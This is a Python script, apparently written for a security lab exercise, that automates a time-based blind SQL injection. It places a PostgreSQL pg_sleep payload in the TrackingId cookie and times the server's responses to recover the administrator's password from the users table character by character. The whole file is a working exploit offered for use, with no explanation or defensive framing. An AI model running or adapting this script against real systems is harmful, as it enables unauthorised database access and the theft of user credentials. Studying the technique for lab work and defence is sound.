#!/usr/bin/env python3
"""
ClusterBomTime.py
Time-based blind SQLi extractor (measures response delays).

Usage:
    python3 ClusterBomTime.py --url https://target.example --tracking TRACKINGID --session SESSIONID
"""
import argparse
import requests
import time

CHARSET = [chr(i) for i in range(32, 127)]
DEFAULT_TIMEOUT = 15.0

def probe_time(url, tracking_base, session, position, char, proxy, timeout, sleep_time, threshold):
    # Example time-based payload for PostgreSQL; adjust for other DBs
    payload = f"{tracking_base}' OR (SELECT CASE WHEN (SUBSTRING((SELECT password FROM users WHERE username='administrator'),{position},1)='{char}') THEN pg_sleep({sleep_time}) ELSE pg_sleep(0) END)--"
    cookies = {"TrackingId": payload, "session": session}
    proxies = {"http": proxy, "https": proxy} if proxy else None
    start = time.time()
    try:
        r = requests.get(url, cookies=cookies, proxies=proxies, timeout=timeout, allow_redirects=False)
    except requests.exceptions.RequestException:
        return False
    elapsed = time.time() - start
    return elapsed >= threshold

def find_value(args):
    url = args.url
    tracking = args.tracking
    session = args.session
    proxy = args.proxy if args.proxy.lower() not in ("", "none", "no") else None
    timeout = args.timeout
    maxlen = args.maxlen
    sleep_time = args.sleep
    threshold = args.threshold

    result = ""
    for pos in range(1, maxlen+1):
        found = False
        for c in CHARSET:
            if probe_time(url, tracking, session, pos, c, proxy, timeout, sleep_time, threshold):
                result += c
                print(f"[+] pos {pos} -> {c} (so far: {result})")
                found = True
                break
        if not found:
            print(f"[-] no char at pos {pos}, assuming end.")
            break
    print("[*] Done. Result:", result)

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--url", required=True)
    p.add_argument("--tracking", help="Base TrackingId value")
    p.add_argument("--session", help="Session cookie")
    p.add_argument("--proxy", default="http://127.0.0.1:8080")
    p.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    p.add_argument("--maxlen", type=int, default=30)
    p.add_argument("--sleep", type=int, default=5, help="DB sleep seconds when condition is true")
    p.add_argument("--threshold", type=float, default=4.0, help="Elapsed seconds threshold to count as match")
    args = p.parse_args()

    if not args.tracking:
        args.tracking = input("TrackingId (base): ").strip()
    if not args.session:
        args.session = input("session cookie value: ").strip()

    if args.proxy.lower() in ("", "none", "no"):
        args.proxy = None

    find_value(args)

if __name__ == "__main__":
    main()
